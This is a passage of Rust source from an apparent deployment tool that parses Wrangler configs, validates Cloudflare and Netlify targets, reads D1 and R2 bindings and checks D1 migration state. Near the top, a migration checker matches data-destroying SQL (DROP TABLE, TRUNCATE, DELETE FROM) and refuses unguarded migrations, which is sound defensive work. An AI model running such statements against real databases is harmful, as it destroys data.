        if sql_word(&tokens, i, "alter") && sql_word(&tokens, i + 1, "table") {
            alter_table = sql_object_name(&tokens, i + 2).map(|t| (i, t));
        }
        if sql_word(&tokens, i, "drop") {
            if sql_word(&tokens, i + 1, "table") {
                let table = sql_object_name(&tokens, i + 2);
                destructive.push((
                    format!("DROP TABLE {}", table.clone().unwrap_or_default()),
                    table,
                ));
            } else if sql_word(&tokens, i + 1, "index") {
                destructive.push(("DROP INDEX".into(), None));
            } else if let Some((_, table)) = alter_table.as_ref() {
                // SQLite: ALTER TABLE t DROP [COLUMN] col
                destructive.push((format!("ALTER TABLE {table} DROP"), Some(table.clone())));
            } else if sql_word(&tokens, i + 1, "column") {
                destructive.push(("DROP COLUMN".into(), None));
            }
        } else if sql_word(&tokens, i, "truncate") {
            let at = if sql_word(&tokens, i + 1, "table") {
                i + 2
            } else {
                i + 1
            };
            let table = sql_object_name(&tokens, at);
            destructive.push((
                format!("TRUNCATE {}", table.clone().unwrap_or_default()),
                table,
            ));
        } else if sql_word(&tokens, i, "delete") && sql_word(&tokens, i + 1, "from") {
            let table = sql_object_name(&tokens, i + 2);
            destructive.push((
                format!("DELETE FROM {}", table.clone().unwrap_or_default()),
                table,
            ));
        }
    }
    if destructive.is_empty() {
        return MigrationVerdict {
            file: file.to_string(),
            safe: true,
            reason: "no destructive statements".into(),
        };
    }
    let unguarded: Vec<String> = destructive
        .iter()
        .filter(|(_, table)| match table {
            Some(table) => !guards.iter().any(|names| names.contains(table)),
            None => guards.is_empty(),
        })
        .map(|(label, _)| label.trim().to_string())
        .collect();
    if unguarded.is_empty() {
        MigrationVerdict {
            file: file.to_string(),
            safe: true,
            reason: "destructive but guarded by _migration_guard_abort".into(),
        }
    } else {
        refuse(format!(
            "destructive WITHOUT _migration_guard_abort guard — refuse ({})",
            unguarded.join(", ")
        ))
    }
}

impl DeploymentTarget {
    pub fn validate(&self) -> Result<(), String> {
        for (label, value) in [
            ("id", self.id.as_str()),
            ("vault", self.vault.as_str()),
            ("account_id", self.account_id.as_str()),
            ("project", self.project.as_str()),
            ("project_dir", self.project_dir.as_str()),
            ("build_command", self.build_command.as_str()),
            ("output_dir", self.output_dir.as_str()),
        ] {
            if value.trim().is_empty() || value.chars().any(|c| c.is_control()) {
                return Err(format!(
                    "deployment target {label} is empty or contains control characters"
                ));
            }
        }
        if self.id.contains('/') || self.id.contains('\\') || self.id == "." || self.id == ".." {
            return Err("deployment target id must be a simple name".into());
        }
        if self.provider == DeploymentProvider::Netlify {
            let plain = crate::engine::netlify::is_plain_id;
            if !plain(&self.account_id)
                || !plain(&self.project)
                || !self.site_id.as_deref().is_some_and(plain)
                || self.config_path.is_none()
                || self.config_digest.is_none()
            {
                return Err("a Netlify target needs the ids that its adoption records".into());
            }
        } else if self.site_id.is_some() {
            return Err("site_id is valid only for Netlify targets".into());
        } else if self.account_id.len() != 32
            || !self.account_id.chars().all(|c| c.is_ascii_hexdigit())
        {
            return Err(
                "deployment target account_id must be a 32-character hexadecimal ID".into(),
            );
        }
        if std::path::Path::new(&self.output_dir).is_absolute()
            || self.output_dir.is_empty()
            || self.output_dir.split(['/', '\\']).any(|part| part == "..")
        {
            return Err("deployment target output_dir must stay inside project_dir".into());
        }
        if self.worker_package_deploy && self.provider != DeploymentProvider::Worker {
            return Err("worker_package_deploy is valid only for Worker targets".into());
        }
        Ok(())
    }
}

/// Local deployment metadata inferred from a Wrangler config. This type has
/// no account or vault fields; those are bound by the engine after policy and
/// credential checks, never by an agent-supplied discovery argument.
#[derive(Debug, Clone, PartialEq, Eq)]
pub struct DiscoveredDeploymentSpec {
    pub provider: DeploymentProvider,
    pub project: String,
    pub project_dir: PathBuf,
    pub build_command: String,
    pub output_dir: String,
    pub worker_package_deploy: bool,
    pub compatibility_date: Option<String>,
    pub compatibility_flags: Vec<String>,
}

impl DiscoveredDeploymentSpec {
    pub fn target_id(&self, account_id: &str) -> String {
        format!(
            "auto-{}-{}-{}",
            account_id,
            self.provider.as_str(),
            sanitize_target_id(&self.project)
        )
    }
}

/// The config file names Wrangler reads by default from a project directory.
pub const DEFAULT_WRANGLER_CONFIGS: [&str; 3] =
    ["wrangler.json", "wrangler.jsonc", "wrangler.toml"];

/// Infer local deployment metadata from a Wrangler JSON/JSONC/TOML config.
/// The config is read but never executed, and only the current workspace may
/// be used as the source directory. The config must be the project's single
/// default Wrangler config: Wrangler and Vaultly's own provisioning and
/// migration checks read that file, so pinning any other file would pin
/// nothing they use.
pub fn discover_deployment_spec(
    config_path: &Path,
    workspace: &Path,
) -> Result<DiscoveredDeploymentSpec, String> {
    let config_path = crate::platform::canonicalize(config_path)
        .map_err(|e| format!("invalid Wrangler config '{}': {e}", config_path.display()))?;
    let project_dir = config_path
        .parent()
        .ok_or_else(|| "Wrangler config has no parent directory".to_string())?
        .to_path_buf();
    if !project_dir.starts_with(workspace) {
        return Err(format!(
            "deployment config must be inside the current workspace ({})",
            workspace.display()
        ));
    }
    let file_name = config_path
        .file_name()
        .and_then(|n| n.to_str())
        .unwrap_or_default();
    if !DEFAULT_WRANGLER_CONFIGS.contains(&file_name) {
        return Err(format!(
            "deployment config must be the project's default Wrangler config ({}), not '{}'",
            DEFAULT_WRANGLER_CONFIGS.join(", "),
            file_name
        ));
    }
    let defaults = DEFAULT_WRANGLER_CONFIGS
        .iter()
        .filter(|name| project_dir.join(name).is_file())
        .count();
    if defaults != 1 {
        return Err(format!(
            "project directory '{}' must contain exactly one default Wrangler config",
            project_dir.display()
        ));
    }

    let raw = fs::read_to_string(&config_path).map_err(|e| {
        format!(
            "cannot read Wrangler config '{}': {e}",
            config_path.display()
        )
    })?;
    let config = parse_wrangler_config(&config_path, &raw)?;
    let project = config
        .get("name")
        .and_then(Value::as_str)
        .filter(|name| !name.trim().is_empty())
        .ok_or_else(|| "Wrangler config must contain a non-empty 'name'".to_string())?
        .to_string();

    let pages_output = config
        .get("pages_build_output_dir")
        .and_then(Value::as_str)
        .filter(|dir| !dir.trim().is_empty());
    let provider = if pages_output.is_some() {
        DeploymentProvider::Pages
    } else if config.get("main").and_then(Value::as_str).is_some() {
        DeploymentProvider::Worker
    } else {
        return Err(
            "Wrangler config must describe a Worker ('main') or Pages ('pages_build_output_dir')"
                .into(),
        );
    };

    let package_path = project_dir.join("package.json");
    let package: Value = serde_json::from_str(
        &fs::read_to_string(&package_path)
            .map_err(|e| format!("cannot read '{}': {e}", package_path.display()))?,
    )
    .map_err(|e| format!("invalid package.json '{}': {e}", package_path.display()))?;
    let scripts = package
        .get("scripts")
        .and_then(Value::as_object)
        .ok_or_else(|| "package.json must contain a scripts object".to_string())?;
    let build_command = if scripts.contains_key("build") {
        "npm run build".to_string()
    } else if project_dir.join("tsconfig.json").is_file() {
        "npm exec tsc -- --noEmit -p tsconfig.json".to_string()
    } else {
        return Err(
            "target needs a package build script or tsconfig.json for a credential-free prebuild"
                .into(),
        );
    };
    let worker_package_deploy = match provider {
        DeploymentProvider::Worker => {
            if !scripts.contains_key("deploy") {
                return Err("Worker adoption requires an npm deploy script so repository predeploy guards cannot be bypassed".into());
            }
            true
        }
        DeploymentProvider::Pages | DeploymentProvider::Netlify => false,
    };

    let compatibility_date = config
        .get("compatibility_date")
        .and_then(Value::as_str)
        .map(str::to_string);
    let compatibility_flags = config
        .get("compatibility_flags")
        .and_then(Value::as_array)
        .map(|flags| {
            flags
                .iter()
                .filter_map(Value::as_str)
                .map(str::to_string)
                .collect::<Vec<_>>()
        })
        .unwrap_or_default();

    Ok(DiscoveredDeploymentSpec {
        provider,
        project,
        project_dir,
        build_command,
        output_dir: pages_output.unwrap_or(".").to_string(),
        worker_package_deploy,
        compatibility_date,
        compatibility_flags,
    })
}

/// Wrangler config syntax, decided by file extension exactly as Wrangler
/// does (`.toml` is TOML, everything else JSON/JSONC).
#[derive(Debug, Clone, Copy, PartialEq, Eq)]
pub enum ConfigFormat {
    Json,
    Toml,
}

impl ConfigFormat {
    pub fn of(path: &Path) -> Self {
        if path.extension().and_then(|e| e.to_str()) == Some("toml") {
            ConfigFormat::Toml
        } else {
            ConfigFormat::Json
        }
    }
}

/// Parse a whole Wrangler config (TOML, or JSON with comments and trailing
/// commas, as Wrangler accepts) into one JSON value. Identity, bindings and
/// environments are all derived from this single parse.
fn parse_wrangler_config(path: &Path, raw: &str) -> Result<Value, String> {
    let value = match ConfigFormat::of(path) {
        ConfigFormat::Toml => {
            let doc = toml_edit::Document::parse(raw.to_string())
                .map_err(|e| format!("invalid Wrangler TOML '{}': {e}", path.display()))?;
            toml_table_to_json(doc.as_table())
        }
        ConfigFormat::Json => JsoncParser::new(raw)
            .parse_document()
            .map_err(|e| format!("invalid Wrangler JSON '{}': {e}", path.display()))?
            .to_value(),
    };
    if !value.is_object() {
        return Err(format!(
            "invalid Wrangler config '{}': top level must be an object",
            path.display()
        ));
    }
    Ok(value)
}

fn read_wrangler_config(config_path: &Path) -> Result<Value, String> {
    let raw = fs::read_to_string(config_path).map_err(|e| {
        format!(
            "cannot read Wrangler config '{}': {e}",
            config_path.display()
        )
    })?;
    parse_wrangler_config(config_path, &raw)
}

/// Refuse a config that names another account than the target's. Wrangler
/// prefers its `account_id` over the account Vaultly passes, so a credential
/// that reaches both accounts would publish to the wrong one.
pub fn check_config_account(config_path: &Path, account_id: &str) -> Result<(), String> {
    let config = read_wrangler_config(config_path)?;
    match config.get("account_id").and_then(Value::as_str) {
        Some(named) if !named.is_empty() && !named.eq_ignore_ascii_case(account_id) => Err(format!(
            "Wrangler config '{}' names Cloudflare account '{named}', but the vault is for '{account_id}'; use the vault of that account, or correct or remove account_id",
            config_path.display()
        )),
        _ => Ok(()),
    }
}

/// What a Pages Worker may need that Vaultly does not set: everything the
/// config declares, at the top level or for an environment, except D1.
pub fn unset_pages_settings(config_path: &Path) -> Result<Vec<&'static str>, String> {
    const KINDS: [&str; 12] = [
        "ai",
        "analytics_engine_datasets",
        "browser",
        "durable_objects",
        "hyperdrive",
        "kv_namespaces",
        "mtls_certificates",
        "queues",
        "r2_buckets",
        "services",
        "vars",
        "vectorize",
    ];
    let config = read_wrangler_config(config_path)?;
    let environments = config.get("env").and_then(Value::as_object);
    let scopes: Vec<&Value> = std::iter::once(&config)
        .chain(environments.into_iter().flat_map(|envs| envs.values()))
        .collect();
    let declared = |value: &Value| match value {
        Value::Array(items) => !items.is_empty(),
        Value::Object(fields) => !fields.is_empty(),
        _ => false,
    };
    Ok(KINDS
        .into_iter()
        .filter(|kind| {
            scopes
                .iter()
                .any(|scope| scope.get(kind).is_some_and(declared))
        })
        .collect())
}

/// Secrets a Worker must have, as its Wrangler config declares them at the
/// top level (`secrets.required`). Wrangler refuses to deploy without them.
pub fn required_worker_secrets(config_path: &Path) -> Result<Vec<String>, String> {
    let config = read_wrangler_config(config_path)?;
    let Some(required) = config.get("secrets").and_then(|s| s.get("required")) else {
        return Ok(Vec::new());
    };
    required
        .as_array()
        .and_then(|names| {
            names
                .iter()
                .map(|name| name.as_str().map(str::to_string))
                .collect()
        })
        .ok_or_else(|| "secrets.required in the Wrangler config is not a list of names".into())
}

/// Parse a TOML file that is not Wrangler's. The error never repeats a line of
/// the file.
pub(crate) fn read_toml(raw: &str) -> Result<Value, String> {
    toml_edit::Document::parse(raw.to_string())
        .map(|doc| toml_table_to_json(doc.as_table()))
        .map_err(|e| e.message().to_string())
}

fn toml_table_to_json(table: &toml_edit::Table) -> Value {
    Value::Object(
        table
            .iter()
            .filter_map(|(k, item)| toml_item_to_json(item).map(|v| (k.to_string(), v)))
            .collect(),
    )
}

fn toml_item_to_json(item: &toml_edit::Item) -> Option<Value> {
    match item {
        toml_edit::Item::None => None,
        toml_edit::Item::Value(value) => Some(toml_value_to_json(value)),
        toml_edit::Item::Table(table) => Some(toml_table_to_json(table)),
        toml_edit::Item::ArrayOfTables(array) => {
            Some(Value::Array(array.iter().map(toml_table_to_json).collect()))
        }
    }
}

fn toml_value_to_json(value: &toml_edit::Value) -> Value {
    match value {
        toml_edit::Value::String(s) => Value::String(s.value().clone()),
        toml_edit::Value::Integer(i) => Value::from(*i.value()),
        toml_edit::Value::Float(f) => serde_json::Number::from_f64(*f.value())
            .map(Value::Number)
            .unwrap_or(Value::Null),
        toml_edit::Value::Boolean(b) => Value::Bool(*b.value()),
        toml_edit::Value::Datetime(d) => Value::String(d.value().to_string()),
        toml_edit::Value::Array(array) => {
            Value::Array(array.iter().map(toml_value_to_json).collect())
        }
        toml_edit::Value::InlineTable(table) => Value::Object(
            table
                .iter()
                .map(|(k, v)| (k.to_string(), toml_value_to_json(v)))
                .collect(),
        ),
    }
}

/// A parsed JSONC value that remembers where each string came from, so a
/// single string value can be rewritten in place without re-serializing
/// (which would drop comments and formatting).
#[derive(Debug, Clone)]
enum JsonNode {
    Object(Vec<(String, JsonNode)>),
    Array(Vec<JsonNode>),
    /// `span` covers the string including its quotes.
    String {
        value: String,
        span: (usize, usize),
    },
    Scalar(Value),
}

impl JsonNode {
    fn to_value(&self) -> Value {
        match self {
            // Later duplicate keys win, as with JSON.parse.
            JsonNode::Object(entries) => Value::Object(
                entries
                    .iter()
                    .map(|(k, v)| (k.clone(), v.to_value()))
                    .collect(),
            ),
            JsonNode::Array(items) => Value::Array(items.iter().map(JsonNode::to_value).collect()),
            JsonNode::String { value, .. } => Value::String(value.clone()),
            JsonNode::Scalar(value) => value.clone(),
        }
    }

    fn get(&self, key: &str) -> Option<&JsonNode> {
        match self {
            JsonNode::Object(entries) => entries.iter().rev().find(|(k, _)| k == key).map(|e| &e.1),
            _ => None,
        }
    }

    fn as_str(&self) -> Option<&str> {
        match self {
            JsonNode::String { value, .. } => Some(value),
            _ => None,
        }
    }
}

/// Minimal JSONC parser (comments and trailing commas, as Wrangler's
/// parseJSONC accepts). Strings are decoded by serde_json.
struct JsoncParser<'a> {
    raw: &'a str,
    bytes: &'a [u8],
    pos: usize,
}

impl<'a> JsoncParser<'a> {
    fn new(raw: &'a str) -> Self {
        Self {
            raw,
            bytes: raw.as_bytes(),
            pos: 0,
        }
    }

    fn parse_document(mut self) -> Result<JsonNode, String> {
        let root = self.parse_value(0)?;
        self.skip_trivia()?;
        if self.pos != self.bytes.len() {
            return Err(format!("unexpected content at byte {}", self.pos));
        }
        Ok(root)
    }

    fn skip_trivia(&mut self) -> Result<(), String> {
        loop {
            match self.bytes.get(self.pos) {
                Some(b' ' | b'\t' | b'\n' | b'\r') => self.pos += 1,
                Some(b'\xEF') if self.raw[self.pos..].starts_with('\u{FEFF}') => self.pos += 3,
                Some(b'/') if self.bytes.get(self.pos + 1) == Some(&b'/') => {
                    while self.pos < self.bytes.len() && self.bytes[self.pos] != b'\n' {
                        self.pos += 1;
                    }
                }
                Some(b'/') if self.bytes.get(self.pos + 1) == Some(&b'*') => {
                    let end = self.raw[self.pos + 2..]
                        .find("*/")
                        .ok_or("unterminated comment in Wrangler JSON")?;
                    self.pos += 2 + end + 2;
                }
                _ => return Ok(()),
            }
        }
    }

    fn parse_value(&mut self, depth: usize) -> Result<JsonNode, String> {
        if depth > 64 {
            return Err("Wrangler JSON is nested too deeply".into());
        }
        self.skip_trivia()?;
        match self.bytes.get(self.pos) {
            Some(b'{') => {
                self.pos += 1;
                let mut entries = Vec::new();
                loop {
                    self.skip_trivia()?;
                    if self.bytes.get(self.pos) == Some(&b'}') {
                        self.pos += 1;
                        return Ok(JsonNode::Object(entries));
                    }
                    let (key, _) = self.parse_string()?;
                    self.skip_trivia()?;
                    if self.bytes.get(self.pos) != Some(&b':') {
                        return Err(format!("expected ':' at byte {}", self.pos));
                    }
                    self.pos += 1;
                    let value = self.parse_value(depth + 1)?;
                    entries.push((key, value));
                    self.skip_trivia()?;
                    match self.bytes.get(self.pos) {
                        Some(b',') => self.pos += 1,
                        Some(b'}') => {}
                        _ => return Err(format!("expected ',' or '}}' at byte {}", self.pos)),
                    }
                }
            }
            Some(b'[') => {
                self.pos += 1;
                let mut items = Vec::new();
                loop {
                    self.skip_trivia()?;
                    if self.bytes.get(self.pos) == Some(&b']') {
                        self.pos += 1;
                        return Ok(JsonNode::Array(items));
                    }
                    items.push(self.parse_value(depth + 1)?);
                    self.skip_trivia()?;
                    match self.bytes.get(self.pos) {
                        Some(b',') => self.pos += 1,
                        Some(b']') => {}
                        _ => return Err(format!("expected ',' or ']' at byte {}", self.pos)),
                    }
                }
            }
            Some(b'"') => {
                let (value, span) = self.parse_string()?;
                Ok(JsonNode::String { value, span })
            }
            Some(_) => {
                let start = self.pos;
                while self.pos < self.bytes.len()
                    && (self.bytes[self.pos].is_ascii_alphanumeric()
                        || matches!(self.bytes[self.pos], b'-' | b'+' | b'.'))
                {
                    self.pos += 1;
                }
                let token = &self.raw[start..self.pos];
                serde_json::from_str::<Value>(token)
                    .ok()
                    .filter(|v| !v.is_object() && !v.is_array() && !v.is_string())
                    .map(JsonNode::Scalar)
                    .ok_or_else(|| format!("invalid value at byte {start}"))
            }
            None => Err("unexpected end of Wrangler JSON".into()),
        }
    }

    fn parse_string(&mut self) -> Result<(String, (usize, usize)), String> {
        let start = self.pos;
        if self.bytes.get(start) != Some(&b'"') {
            return Err(format!("expected string at byte {start}"));
        }
        let mut i = start + 1;
        loop {
            match self.bytes.get(i) {
                None => return Err("unterminated string in Wrangler JSON".into()),
                Some(b'\\') => i += 2,
                Some(b'"') => break,
                Some(_) => i += 1,
            }
        }
        let end = i + 1;
        let value: String = serde_json::from_str(&self.raw[start..end])
            .map_err(|e| format!("invalid string at byte {start}: {e}"))?;
        self.pos = end;
        Ok((value, (start, end)))
    }
}

/// A D1 database binding read from a Wrangler config. Account identity is
/// bound separately by the engine from the vault — never from agent input.
/// `database_name` or `database_id` may be empty: Wrangler accepts such
/// bindings and provisions them itself; Vaultly reports them as
/// unverifiable and never bootstraps them.
#[derive(Debug, Clone, PartialEq, Eq)]
pub struct D1Binding {
    pub binding: String,
    pub database_name: String,
    pub database_id: String,
    pub migrations_dir: Option<String>,
    /// Glob (relative to the migrations directory) selecting migration
    /// files; Wrangler's default is `*.sql`.
    pub migrations_pattern: Option<String>,
    /// Table recording applied migrations; Wrangler's default is
    /// `d1_migrations`.
    pub migrations_table: Option<String>,
    /// Wrangler environment (`env.<name>`) declaring this binding; `None`
    /// for the top level. Environments do not inherit `d1_databases`.
    pub env: Option<String>,
}

fn json_str(entry: &Value, key: &str) -> String {
    entry
        .get(key)
        .and_then(Value::as_str)
        .unwrap_or("")
        .to_string()
}

fn json_opt_str(entry: &Value, key: &str) -> Option<String> {
    entry
        .get(key)
        .and_then(Value::as_str)
        .filter(|s| !s.trim().is_empty())
        .map(str::to_string)
}

/// One binding array and the `env.<name>` it belongs to (`None`: top level).
type BindingScope<'v> = (Option<String>, &'v Vec<Value>);

/// Binding arrays of the top level and of every `env.<name>` section.
fn config_binding_scopes<'v>(
    config: &'v Value,
    key: &str,
) -> Result<Vec<BindingScope<'v>>, String> {
    let mut scopes = Vec::new();
    let mut push = |env: Option<String>, section: &'v Value| -> Result<(), String> {
        match section.get(key) {
            None => Ok(()),
            Some(Value::Array(arr)) => {
                scopes.push((env, arr));
                Ok(())
            }
            Some(_) => Err(format!("{key} must be an array")),
        }
    };
    push(None, config)?;
    if let Some(envs) = config.get("env").and_then(Value::as_object) {
        for (name, section) in envs {
            push(Some(name.clone()), section)?;
        }
    }
    Ok(scopes)
}

/// Read the `d1_databases` bindings of a Wrangler config, from the top level
/// and from every `env.<name>` section.
pub fn wrangler_d1_bindings(config_path: &Path) -> Result<Vec<D1Binding>, String> {
    let config = read_wrangler_config(config_path)?;
    let mut out = Vec::new();
    for (env, entries) in config_binding_scopes(&config, "d1_databases")? {
        for entry in entries {
            let binding = json_str(entry, "binding");
            if binding.is_empty() {
                return Err("d1_databases entries need a binding name".into());
            }
            out.push(D1Binding {
                binding,
                database_name: json_str(entry, "database_name"),
                database_id: json_str(entry, "database_id"),
                migrations_dir: json_opt_str(entry, "migrations_dir"),
                migrations_pattern: json_opt_str(entry, "migrations_pattern"),
                migrations_table: json_opt_str(entry, "migrations_table"),
                env: env.clone(),
            });
        }
    }
    Ok(out)
}

/// The Pages environment a deployment of `branch` goes to, decided as
/// Wrangler decides it: no branch, or the project's production branch, is
/// production; every other branch is a preview.
pub fn pages_environment(branch: Option<&str>, production_branch: Option<&str>) -> &'static str {
    match branch {
        Some(branch) if production_branch != Some(branch) => "preview",
        _ => "production",
    }
}

/// Wrangler config keys an environment does not inherit. For Pages, an
/// `env.production` or `env.preview` section that sets any of them replaces
/// the top level's values for all of them.
const NON_INHERITABLE_KEYS: &[&str] = &[
    "ai",
    "analytics_engine_datasets",
    "browser",
    "d1_databases",
    "durable_objects",
    "hyperdrive",
    "kv_namespaces",
    "mtls_certificates",
    "queues",
    "r2_buckets",
    "send_email",
    "services",
    "vars",
    "vectorize",
];

/// The D1 bindings a Pages deployment to `environment` gets from a Wrangler
/// config.
pub fn pages_d1_bindings(config_path: &Path, environment: &str) -> Result<Vec<D1Binding>, String> {
    let overrides = read_wrangler_config(config_path)?
        .get("env")
        .and_then(|envs| envs.get(environment))
        .and_then(Value::as_object)
        .is_some_and(|section| {
            section
                .keys()
                .any(|key| NON_INHERITABLE_KEYS.contains(&key.as_str()))
        });
    let scope = overrides.then_some(environment);
    Ok(wrangler_d1_bindings(config_path)?
        .into_iter()
        .filter(|binding| binding.env.as_deref() == scope)
        .collect())
}

/// An R2 bucket binding read from a Wrangler config. Account identity is
/// bound separately by the engine from the vault — never from agent input.
#[derive(Debug, Clone, PartialEq, Eq)]
pub struct R2Binding {
    pub binding: String,
    /// Empty when Wrangler is left to provision the bucket itself.
    pub bucket_name: String,
    pub preview_bucket_name: Option<String>,
    /// `remote: true` references a bucket owned elsewhere; Vaultly never
    /// creates those, it only ensures locally-owned buckets exist.
    pub remote: bool,
    /// Data-location jurisdiction (`eu`, `fedramp`), sent to Cloudflare as
    /// the `cf-r2-jurisdiction` header.
    pub jurisdiction: Option<String>,
}

/// R2 jurisdictions Vaultly recognizes for list/create calls.
pub const R2_JURISDICTIONS: &[&str] = &["default", "eu", "fedramp"];

/// Read the top-level `r2_buckets` bindings of a Wrangler config (the ones
/// `wrangler deploy` without `--env` binds).
pub fn wrangler_r2_bindings(config_path: &Path) -> Result<Vec<R2Binding>, String> {
    let config = read_wrangler_config(config_path)?;
    let mut out = Vec::new();
    for (env, entries) in config_binding_scopes(&config, "r2_buckets")? {
        if env.is_some() {
            continue;
        }
        for entry in entries {
            let binding = json_str(entry, "binding");
            if binding.is_empty() {
                return Err("r2_buckets entries need a binding name".into());
            }
            out.push(R2Binding {
                binding,
                bucket_name: json_str(entry, "bucket_name"),
                preview_bucket_name: json_opt_str(entry, "preview_bucket_name"),
                remote: entry
                    .get("remote")
                    .and_then(Value::as_bool)
                    .unwrap_or(false),
                jurisdiction: json_opt_str(entry, "jurisdiction"),
            });
        }
    }
    Ok(out)
}

fn is_plain_token(s: &str) -> bool {
    !s.is_empty()
        && s.bytes()
            .all(|b| b.is_ascii_alphanumeric() || b == b'-' || b == b'_')
}

/// Rewrite the `database_id` of the top-level `d1_databases` entry whose
/// `database_name` matches, preserving every other byte (comments and
/// formatting included). The format comes from the config's file extension,
/// as in binding parsing. Only the entry object itself is patched; entries in
/// `env.*`, comments and other objects are never touched. Used after Vaultly
/// provisions a missing D1 so the repository keeps pointing at the account's
/// database. Only plain ASCII name/id tokens are accepted; anything exotic
/// fails safe with a manual-edit message.
pub fn patch_d1_database_id(
    raw: &str,
    format: ConfigFormat,
    database_name: &str,
    new_id: &str,
) -> Result<String, String> {
    if !is_plain_token(database_name) || !is_plain_token(new_id) {
        return Err(
            "refusing to patch database_id for unexpected characters; update it manually".into(),
        );
    }
    let mut spans = Vec::new();
    match format {
        ConfigFormat::Json => {
            let root = JsoncParser::new(raw)
                .parse_document()
                .map_err(|e| format!("cannot patch Wrangler JSON: {e}"))?;
            let Some(JsonNode::Array(entries)) = root.get("d1_databases") else {
                return Err(
                    "no d1_databases section found; add the provisioned database_id manually"
                        .into(),
                );
            };
            for entry in entries {
                if entry.get("database_name").and_then(JsonNode::as_str) != Some(database_name) {
                    continue;
                }
                match entry.get("database_id") {
                    Some(JsonNode::String { span, .. }) => spans.push(span.0..span.1),
                    _ => {
                        return Err(format!(
                        "database '{database_name}' has no string database_id; update it manually"
                    ))
                    }
                }
            }
        }
        ConfigFormat::Toml => {
            let doc = toml_edit::Document::parse(raw.to_string())
                .map_err(|e| format!("cannot patch Wrangler TOML: {e}"))?;
            let tables: Vec<(Option<String>, Option<&toml_edit::Value>)> =
                match doc.as_table().get("d1_databases") {
                    Some(toml_edit::Item::ArrayOfTables(array)) => array
                        .iter()
                        .map(|t| {
                            (
                                t.get("database_name")
                                    .and_then(|i| i.as_str())
                                    .map(str::to_string),
                                t.get("database_id").and_then(|i| i.as_value()),
                            )
                        })
                        .collect(),
                    Some(toml_edit::Item::Value(toml_edit::Value::Array(array))) => array
                        .iter()
                        .filter_map(|v| v.as_inline_table())
                        .map(|t| {
                            (
                                t.get("database_name")
                                    .and_then(|v| v.as_str())
                                    .map(str::to_string),
                                t.get("database_id"),
                            )
                        })
                        .collect(),
                    _ => return Err(
                        "no d1_databases section found; add the provisioned database_id manually"
                            .into(),
                    ),
                };
            for (name, id) in tables {
                if name.as_deref() != Some(database_name) {
                    continue;
                }
                match id.filter(|v| v.is_str()).and_then(|v| v.span()) {
                    Some(span) => spans.push(span),
                    None => {
                        return Err(format!(
                        "database '{database_name}' has no string database_id; update it manually"
                    ))
                    }
                }
            }
        }
    }
    match spans.as_slice() {
        [] => Err(format!(
            "database '{database_name}' not found in d1_databases; add the provisioned database_id manually"
        )),
        [span] => {
            let mut patched = String::with_capacity(raw.len() + new_id.len());
            patched.push_str(&raw[..span.start]);
            patched.push('"');
            patched.push_str(new_id);
            patched.push('"');
            patched.push_str(&raw[span.end..]);
            Ok(patched)
        }
        _ => Err(format!(
            "database '{database_name}' is declared more than once in d1_databases; update it manually"
        )),
    }
}

/// Normalize the query-response shapes emitted for D1 queries across
/// transports into individual query-response objects:
/// - Wrangler CLI: `[{results:[…], success:…}]` (array of responses)
/// - REST API: `{success:…, result:[{results:[…], success:…}]}` (envelope
///   whose `result` is an array of responses)
/// - Single response object: `{results:[…], success:…}`
fn flatten_d1_batches(payload: &Value) -> Vec<&Value> {
    match payload {
        Value::Array(arr) => arr.iter().collect(),
        Value::Object(map) => match map.get("result") {
            Some(Value::Array(arr)) => arr.iter().collect(),
            _ => vec![payload],
        },
        _ => vec![],
    }
}

/// Extract applied migration names from a D1 `SELECT name FROM d1_migrations`
/// response. Accepts the response shapes Wrangler/REST have emitted across
/// versions (see `flatten_d1_batches`).
pub fn extract_applied_migration_names(payload: &Value) -> Vec<String> {
    let mut names = Vec::new();
    for batch in flatten_d1_batches(payload) {
        if let Some(arr) = batch.get("results").and_then(Value::as_array) {
            for row in arr {
                if let Some(name) = row.get("name").and_then(Value::as_str) {
                    names.push(name.to_string());
                }
            }
        }
    }
    names.sort();
    names.dedup();
    names
}

/// Default Wrangler table recording applied D1 migrations.
pub const DEFAULT_MIGRATIONS_TABLE: &str = "d1_migrations";

/// `SELECT name FROM "<table>"` with the table quoted as an identifier.
pub fn d1_migration_query_sql(table: &str) -> String {
    format!("SELECT name FROM \"{}\"", table.replace('"', "\"\""))
}

fn d1_error_messages(value: &Value) -> Vec<String> {
    value
        .get("errors")
        .and_then(Value::as_array)
        .map(|arr| {
            arr.iter()
                .filter_map(|e| e.get("message").and_then(Value::as_str))
                .map(|s| s.to_string())
                .collect()
        })
        .unwrap_or_default()
}

/// Parse a D1 `SELECT name FROM <migrations table>` REST response into
/// applied migration names. Only a failure whose message says the
/// migrations table does not exist (`no such table: <table>`) means a fresh
/// database with zero applied migrations. Every other failure, including a
/// batch without `success: true` and without a recognizable message, is
/// returned as an error so the caller reports the database as unverifiable.
pub fn parse_d1_migration_query(payload: &Value, table: &str) -> Result<Vec<String>, String> {
    let missing_table = format!("no such table: {}", table.to_ascii_lowercase());
    let is_fresh = |messages: &[String]| {
        !messages.is_empty()
            && messages
                .iter()
                .all(|m| m.to_ascii_lowercase().contains(&missing_table))
    };
    // REST envelopes report failures at the top level, often with an empty
    // `result` array and no per-batch object to inspect.
    if let Value::Object(map) = payload {
        if map.contains_key("success") && map.get("success").and_then(Value::as_bool) != Some(true)
        {
            let top_errors = d1_error_messages(payload);
            if is_fresh(&top_errors) {
                return Ok(Vec::new());
            }
            if top_errors.is_empty() {
                return Err("D1 query failed without an error message".into());
            }
            return Err(top_errors.join("; "));
        }
        if let Some(Value::Array(result)) = map.get("result") {
            if result.is_empty() {
                return if map.get("success").and_then(Value::as_bool) == Some(true) {
                    Ok(Vec::new())
                } else {
                    Err("D1 query returned no result and no success flag".into())
                };
            }
        }
    }
    let batches = flatten_d1_batches(payload);
    if batches.is_empty() {
        let shape = match payload {
            Value::Null => "null",
            Value::Bool(_) => "boolean",
            Value::Number(_) => "number",
            Value::String(_) => "string",
            Value::Array(_) => "array",
            Value::Object(_) => "object",
        };
        return Err(format!("unexpected D1 response shape: {shape}"));
    }
    let mut errors = Vec::new();
    let mut names = Vec::new();
    for batch in batches {
        let success = batch
            .get("success")
            .and_then(Value::as_bool)
            .unwrap_or(false);
        if !success {
            let messages = d1_error_messages(batch);
            // Fresh databases have no migration tracking table yet.
            if is_fresh(&messages) {
                continue;
            }
            if messages.is_empty() {
                errors.push("D1 query batch did not report success".to_string());
            }
            errors.extend(messages);
            continue;
        }
        if let Some(arr) = batch.get("results").and_then(Value::as_array) {
            for row in arr {
                if let Some(name) = row.get("name").and_then(Value::as_str) {
                    names.push(name.to_string());
                }
            }
        }
    }
    if !errors.is_empty() {
